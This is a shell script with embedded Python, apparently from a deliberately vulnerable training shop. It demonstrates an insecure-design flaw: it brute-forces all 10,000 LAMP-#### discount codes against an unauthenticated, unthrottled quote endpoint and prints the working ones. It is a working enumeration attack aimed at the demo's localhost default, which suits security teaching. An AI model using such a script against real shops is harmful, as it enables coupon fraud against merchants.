#!/bin/sh
# Scenario 06 - A06 Insecure Design: discount-code guessing.
#
# POST /api/cart/quote tells anyone, without logging in, whether a discount code
# is valid, with no rate limit and no lock-out. The codes follow the guessable
# pattern LAMP-####, so the whole space can be enumerated automatically. This
# script brute-forces all 10000 candidates and prints the working codes.
# Targets only this demo shop.
#
# Usage: scenarios/06_discount_guessing.sh [base-url]
#        base-url defaults to http://127.0.0.1:8080
set -eu

BASE="${1:-http://127.0.0.1:8080}"
echo "Target: $BASE"
echo "Brute-forcing the LAMP-#### pattern (10000 candidates), unauthenticated,"
echo "against POST /api/cart/quote ..."
echo

python3 -I - "$BASE" <<'PY'
import http.client, json, sys, time
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import urlsplit

u = urlsplit(sys.argv[1])
host, port = u.hostname, u.port or 80
cart = {"items": [{"product_id": 1, "quantity": 1}]}

def probe(n):
    code = "LAMP-%04d" % n
    conn = http.client.HTTPConnection(host, port, timeout=10)
    try:
        conn.request("POST", "/api/cart/quote",
                     json.dumps({**cart, "discount_code": code}),
                     {"Content-Type": "application/json"})
        r = conn.getresponse()
        data = json.loads(r.read())
    finally:
        conn.close()
    if r.status == 200 and data.get("discount_code"):
        return code, data["discount_cents"], data["subtotal_cents"]
    return None

start = time.time()
found = [r for r in ThreadPoolExecutor(max_workers=8).map(probe, range(10000)) if r]
elapsed = time.time() - start

print("Tried 10000 codes in %.1fs, no authentication and no throttling." % elapsed)
print("Working codes recovered:")
for code, cents, subtotal in sorted(found):
    pct = round(cents * 100 / subtotal)
    print("  %-10s  %2d%% off  (saves %d.%02d EUR on this cart)" % (code, pct, cents // 100, cents % 100))
PY
echo
echo "Done. See docs/scenarios/06-discount-code-guessing.en.md for how this would be fixed."
